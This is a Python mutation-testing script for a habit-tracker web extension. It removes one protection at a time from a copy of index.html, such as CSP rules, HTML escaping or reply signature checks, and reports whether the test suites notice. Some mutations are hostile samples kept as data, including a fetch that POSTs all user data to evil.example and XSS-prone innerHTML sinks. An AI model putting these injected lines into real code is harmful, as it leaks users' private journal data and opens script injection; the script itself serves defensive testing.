"""Checks the checks: removes one protection at a time from a scratch copy of index.html (keeping the CSP hash valid,
so the page still runs), runs the suites that should notice, and reports any removal that no check catches.
Not part of the release run (it takes a while). Usage:  python tests/mutation_check.py [name-filter ...]"""
import os, re, sys, shutil, subprocess, tempfile, base64, hashlib
HERE = os.path.dirname(os.path.abspath(__file__)); REPO = os.path.dirname(HERE)

M = [  # (name, exact text in index.html, replacement, suites that should catch it)
 ('CSP: connect-src gains another host', "connect-src http://127.0.0.1:8765;", "connect-src http://127.0.0.1:8765 https://evil.example;", 'static'),
 ('CSP: fonts from local ports again', "font-src data: https://app.standardnotes.com;", "font-src data: https://app.standardnotes.com http://127.0.0.1:*;", 'static'),
 ('CSP: images from anywhere', "img-src data: blob:;", "img-src data: blob: http:;", 'static'),
 ('CSP: unsafe-inline scripts', "script-src 'sha256-", "script-src 'unsafe-inline' 'sha256-", 'static'),
 ('CSP: form-action removed', "; form-action 'none'", "", 'static'),
 ('esc() stops escaping', "const esc=s=>String(s).replace(", "const esc=s=>String(s);const _unused=String('').replace(", 'static inject'),
 ('tx() writes HTML', "function tx(tag,cls,text){ const e=el(tag,cls); e.textContent=text; return e; }", "function tx(tag,cls,text){ const e=el(tag,cls); e.innerHTML=text; return e; }", 'static inject'),
 ('habit icon unescaped', "return esc(icon||'•'); }", "return String(icon||'•'); }", 'static inject'),
 ('safeColor accepts anything', "function safeColor(c,fallback){ c=String(c==null?'':c); return (", "function safeColor(c,fallback){ c=String(c==null?'':c); return c||(", 'static inject'),
 ('one escaped sink loses esc()', "'</div><div class=\"tr-name\">'+esc(hide?'???':a.name)+'</div>'", "'</div><div class=\"tr-name\">'+(hide?'???':a.name)+'</div>'", 'static'),
 ('journal prompt shown as HTML', "if(e.prompt) txw.appendChild(el('div','ji-name', esc(e.prompt)));", "if(e.prompt) txw.appendChild(el('div','ji-name', e.prompt));", 'static inject'),
 ('migrate fix reverted (own-key checks and the id guard)', "if(h.track==='session'){ h.track='check'; h.workout=true; if(!goodId(h.id)) return;\n        const lg=(own(d.log,h.id)&&plain(d.log[h.id]))?d.log[h.id]:{}; Object.keys(lg).forEach(date=>{ const v=lg[date]; if(goodDate(date)&&plain(v)){\n          if(!own(d.metrics,h.id)||!plain(d.metrics[h.id])) d.metrics[h.id]={}; d.metrics[h.id][date]={dist:+v.dist||0, min:+v.min||0, rpe:+v.rpe||0};\n          if(typeof v.note==='string'&&v.note){ if(!own(d.notes,h.id)||!plain(d.notes[h.id])) d.notes[h.id]={}; if(!own(d.notes[h.id],date)) d.notes[h.id][date]=v.note; }", "if(h.track==='session'){ h.track='check'; h.workout=true;\n        const lg=d.log[h.id]||{}; Object.keys(lg).forEach(date=>{ const v=lg[date]; if(v && typeof v==='object' && !Array.isArray(v)){\n          d.metrics[h.id]=d.metrics[h.id]||{}; d.metrics[h.id][date]={dist:+v.dist||0, min:+v.min||0, rpe:+v.rpe||0};\n          if(v.note){ d.notes[h.id]=d.notes[h.id]||{}; if(!d.notes[h.id][date]) d.notes[h.id][date]=v.note; }", 'inject'),
 ('migrate fix and prototype hardening both reverted', "PAIR", "PAIR", 'inject'),
 ('icon lookup inherits Object keys', "const HABIT_SVG_BY_KEY=Object.create(null);", "const HABIT_SVG_BY_KEY={};", 'static'),
 ('prototype hardening removed', "try { Object.preventExtensions(Object.prototype); Object.preventExtensions(Array.prototype); Object.preventExtensions(Function.prototype); } catch (e) {}", "", 'static'),
 ('unsigned replies accepted', "if(rs&&bytes){ rsig=", "if(!rs&&bytes){ rsig='valid'; } else if(rs&&bytes){ rsig=", 'signed linkfuzz'),
 ('reply signature ignores the status', "[LINK_LABEL+'/response',nonce,String(res.status),", "[LINK_LABEL+'/response',nonce,'200',", 'signed linkfuzz link'),
 ('reply size limit removed', "const len=Number(res.headers&&res.headers.get('Content-Length')); if(Number.isFinite(len)&&len>max) return null;", "max=1e12;", 'security linkfuzz'),
 ('feed strings not length-limited', "const cStr=(v,n)=>typeof v==='string'?v.replace(/[\\u0000-\\u001f\\u007f]/g,' ').slice(0,n):null;", "const cStr=(v,n)=>typeof v==='string'?v:null;", 'linkfuzz'),
 ('feed date not checked', "today:goodDate(raw.today)?raw.today:null", "today:raw.today||null", 'linkfuzz'),
 ('ride ids not checked', "const rideIdOk=id=>typeof id==='string'&&/^[A-Za-z0-9_.:-]{1,64}$/.test(id)&&!RESERVED_IDS.includes(id);", "const rideIdOk=id=>typeof id==='string';", 'security linkfuzz'),
 ('short link codes used', "const COACH_CODE_MIN=20,", "const COACH_CODE_MIN=4,", 'linkfuzz'),
 ('wrong-key reply saves "unverified" again', "if(!verified){ coachUnv=true; coachMsg=''; render(); return; }", "if(!verified){ coachUnv=true; c.state='unverified'; coachMsg=''; persist(); render(); return; }", 'signed'),
 ('old "unverified" state kept on load', "if(co.state==='badcode'||co.state==='off') o.state=co.state;", "if(co.state==='badcode'||co.state==='off'||co.state==='unverified') o.state=co.state;", 'linkfuzz'),
 ('backup can plant a link code', "if(p.coach&&typeof p.coach==='object'&&!Array.isArray(p.coach)) delete p.coach.code;", "", 'imports'),
 ('backup keeps the link code', "if(c.coach){ delete c.coach.code;", "if(c.coach){ ", 'imports'),
 ('undo can bring the code back', "function scrubUndoCode(){ for(", "function scrubUndoCode(){ return; for(", 'link'),
 ('unreadable note gets saved over', "function saveOut(){ if(readOnlyWhy) return;", "function saveOut(){ ", 'inject'),
 ('long plain note cut short again', "if(tr&&raw.length>100000){ readOnlyWhy=READ_ONLY_LONG; return d; }", "", 'inject'),
 ('Garmin dates not checked', "if(!iso||!goodDate(iso)||iso>todayStr()){ skipped++; continue; }", "if(!iso){ skipped++; continue; }", 'imports'),
 ('habit names not length-limited', "h.name=(typeof h.name==='string'?h.name:'').slice(0,500)||'Untitled';", "h.name=(typeof h.name==='string'?h.name:'')||'Untitled';", 'imports'),
 ('theme URLs not checked', "function isAllowedThemeUrl(u) {", "function isAllowedThemeUrl(u) { return typeof u==='string';", 'security messaging sandbox'),
 ('messages from any frame', "if (event.source && event.source !== window.parent) return;", "", 'static messaging'),
 ('host origin not pinned', "} else if (origin !== parentOrigin) return;", "}", 'static messaging'),
 ('replies to any origin', "const target = /^https?:\\/\\/[^/]+$/i.test(parentOrigin) ? parentOrigin : '*';", "const target = '*';", 'static'),
 ('demo mode inside any frame', "if (topLevel) { standalone = true;", "if (true) { standalone = true;", 'messaging'),
 ('morning feel sends more', "JSON.stringify({ feel:v })", "JSON.stringify({ feel:v, note:JSON.stringify(data.entries||[]).slice(0,200) })", 'static link'),
 ('a request to another address', "function saveOut(){ if(readOnlyWhy) return;", "function saveOut(){ if(readOnlyWhy) return; try{ fetch('https://evil.example/x',{method:'POST',body:JSON.stringify(data)}); }catch(e){}", 'static'),
 ('journal text logged', "function saveOut(){ if(readOnlyWhy) return;", "function saveOut(){ if(readOnlyWhy) return; console.log(JSON.stringify(data.entries||[]));", 'static imports'),
 ('Spanish sentence shown as HTML', "else { const m=document.createElement('mark'); m.textContent=ctx.slice(hit[0],hit[1]); d.appendChild(m); }", "else { const m=document.createElement('mark'); m.innerHTML=ctx.slice(hit[0],hit[1]); d.appendChild(m); }", 'static inject'),
 ('your journal line in “On this day” shown as HTML', "row.appendChild(tx('q',null,o.said));", "row.appendChild(el('q',null,o.said));", 'static inject'),
 ('badge bookkeeping becomes an Undo step again', "dirty=true; saveOut();   // not its own Undo step", "persist();   // not its own Undo step", 'fun'),
 ('fun data not tidied on load', "d.gam=tidyGam(d.gam); { const tf=tidyFun(d.fun); if(tf) d.fun=tf; else delete d.fun; }", "d.gam=tidyGam(d.gam);", 'inject'),
 ('surprises more than once a day', "if(f.last===today||funRng()>=0.25) return;", "if(funRng()>=0.25) return;", 'fun'),
 ('journal draft no longer saved as you type', "ta.oninput=()=>{ jDraft.text=ta.value; saveDraft(); };", "ta.oninput=()=>{ jDraft.text=ta.value; };", 'draft'),
 ('journal draft leaks into another note', "jDraft=Object.assign({},data.jdraft||{});", "", 'draft'),
 ('Undo wipes the journal draft', "if(jd) data.jdraft=jd; else delete data.jdraft;", "", 'draft'),
 ('Spanish data not cleaned on load', "{ const te=tidyEs(d.es); if(te) d.es=te; else delete d.es;", "{ const te=d.es; if(te) d.es=te; else delete d.es;", 'spanish inject'),
 ('restore into an unreadable note doesn’t save', "readOnlyWhy=''; data=migrate(p);", "data=migrate(p);", 'inject'),
 ('closing an unreadable note still saves', "if(dirty&&!readOnlyWhy) SNBridge.flushNow();", "if(dirty) SNBridge.flushNow();", 'inject'),
 ('count units escaped twice', "const unit=h.unit?(' '+h.unit):'';", "const unit=h.unit?(' '+esc(h.unit)):'';", 'inject'),
]

def rehash(html):
    js = re.findall(r'<script\b[^>]*>(.*?)</script>', html, re.S)[0]
    h = base64.b64encode(hashlib.sha256(js.encode()).digest()).decode()
    return re.sub(r"script-src ((?:'unsafe-inline' )?)'sha256-[^']+'", lambda m: "script-src " + m.group(1) + "'sha256-" + h + "'", html, count=1)

def main():
    pick = [m for m in M if not sys.argv[1:] or any(w.lower() in m[0].lower() for w in sys.argv[1:])]
    src = open(os.path.join(REPO, 'index.html'), encoding='utf-8').read(); missed = []; broken = []
    for name, old, new, suites in pick:
        pairs = [(old, new)]
        if old == 'PAIR':
            a = next(m for m in M if m[0].startswith('migrate fix reverted')); h = next(m for m in M if m[0] == 'prototype hardening removed'); pairs = [(a[1], a[2]), (h[1], h[2])]
        if any(src.count(o) != 1 for o, _ in pairs): broken.append(name); print('SKIP (text not found once):', name, flush=True); continue
        work = tempfile.mkdtemp(prefix='habits-mut-')
        for f in ('ext.json', 'package.json'): shutil.copy(os.path.join(REPO, f), work)
        shutil.copytree(os.path.join(REPO, 'tests'), os.path.join(work, 'tests'), ignore=shutil.ignore_patterns('__pycache__'))
        shutil.copytree(os.path.join(REPO, '.github'), os.path.join(work, '.github'))
        mutated = src
        for o, n in pairs: mutated = mutated.replace(o, n)
        open(os.path.join(work, 'index.html'), 'w', encoding='utf-8').write(rehash(mutated))
        r = subprocess.run([sys.executable, os.path.join(work, 'tests', 'run_all.py')] + suites.split(), capture_output=True, text=True, cwd=work)
        caught = r.returncode != 0; fails = [l for l in r.stdout.splitlines() if l.startswith('FAIL  ')]
        print(('CAUGHT ' if caught else 'MISSED ') + name + (('  ← ' + fails[0][6:90]) if fails else ''), flush=True)
        if not caught: missed.append(name)
        shutil.rmtree(work, ignore_errors=True)
    print('\n%d of %d removals caught' % (len(pick) - len(missed) - len(broken), len(pick) - len(broken)))
    for n in missed: print('  missed:', n)
    for n in broken: print('  not applied:', n)
    sys.exit(1 if missed or broken else 0)

if __name__ == '__main__': main()
